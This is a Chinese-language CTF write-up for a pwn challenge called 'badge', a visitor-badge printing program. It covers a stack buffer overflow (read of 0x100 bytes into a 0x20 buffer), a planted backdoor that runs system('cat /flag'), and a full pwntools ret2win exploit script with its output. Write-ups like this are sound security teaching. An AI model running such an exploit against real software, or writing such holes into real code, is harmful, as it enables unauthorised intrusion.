# badge 题解

这题不用自己拼 shellcode 或 ROP 链：程序里已经有一段能读出 flag 的代码，关键是找到它，再把返回地址改过去。

拿到附件，`file` 和 `checksec` 走一遍：

```
$ file badge
badge: ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked,
interpreter /lib64/ld-linux-x86-64.so.2, ..., stripped

$ checksec --file=badge
    Arch:       amd64-64-little
    RELRO:      Partial RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        No PIE (0x400000)
```

这里真正有用的是两点：输入能覆盖返回地址，而且目标函数地址固定。NX 不影响这条路，因为我们要跳到的是程序里已有的代码。

正常玩一下：

```
访客登记系统 v0.3
2019-03-12 / 实习生老王

请输入访客姓名：
> Alice

正在打印访客证...
姓名：Alice
打印完成。
```

就是个打印访客证的小程序，输入什么打印什么，看着挺正常。

![checksec](images/01-checksec.png)

*图 1：checksec，Partial RELRO、No PIE*

真正露馅的是 `strings`：

```
$ strings -tx badge | grep 'cat /flag'
   2008 cat /flag
```

`cat /flag` 直接写在字符串表里。附件 strip 过，函数名没了，但顺着 `0x2008` 找引用它的地方，会落到 `0x401176`。gdb 里看一眼：

![backdoor](images/02-backdoor.png)

*图 2：gdb 里 backdoor 的反汇编（`x/8i 0x401176`）*

Ghidra 里那个函数就是一句 `system("cat /flag")`，后面跟一个 `exit(0)`：

![backdoor-ghidra](images/02b-backdoor-ghidra.png)

*图 3：`FUN_00401176`*

那就直接跳过去。`main` 里关键就这几行：

```asm
pwndbg> disassemble 0x4011da,0x401240
   0x00000000004011da:	push   rbp
   0x00000000004011db:	mov    rbp,rsp
   0x00000000004011de:	sub    rsp,0x20
   ...
   0x0000000000401223:	lea    rax,[rbp-0x20]
   0x0000000000401227:	mov    edx,0x100
   0x000000000040122c:	mov    rsi,rax
   0x000000000040122f:	mov    edi,0x0
   0x0000000000401234:	call   0x401060 <read@plt>
```

`buf` 在 `rbp-0x20`，`read` 却给了 `0x100` 字节；中间隔着 8 字节 saved rbp，所以返回地址在 `0x20 + 8 = 40`。

我不爱手算，直接 cyclic 对一下：

```
$ pwn cyclic -l 0x6161616c6161616b
40
```

![offset](images/03-offset.png)

*图 4：偏移 40*

exp 就这么点东西：

```python
#!/usr/bin/env python3
import sys

from pwn import *

context.arch = 'amd64'
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./badge')

BACKDOOR = 0x401176        # system("cat /flag") 那段
OFFSET = 0x20 + 8          # buf[0x20] + saved rbp

p.recvuntil('请输入访客姓名：'.encode())
p.sendline(b'A' * OFFSET + p64(BACKDOOR))

print(p.recvall(timeout=3).decode(errors='replace'), end='')
```

跑一下：

```
$ python3 solve.py
...
正在打印访客证...
姓名：AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAv@
警告：姓名长度超出打印区域。
flag{local_test_flag}
```

![getshell](images/04-getshell.png)

*图 5：拿到 flag*

那行「警告」是程序自己发现名字太长打的，和利用没关系——跳到 backdoor 之后 `cat` 完就 `exit` 了。
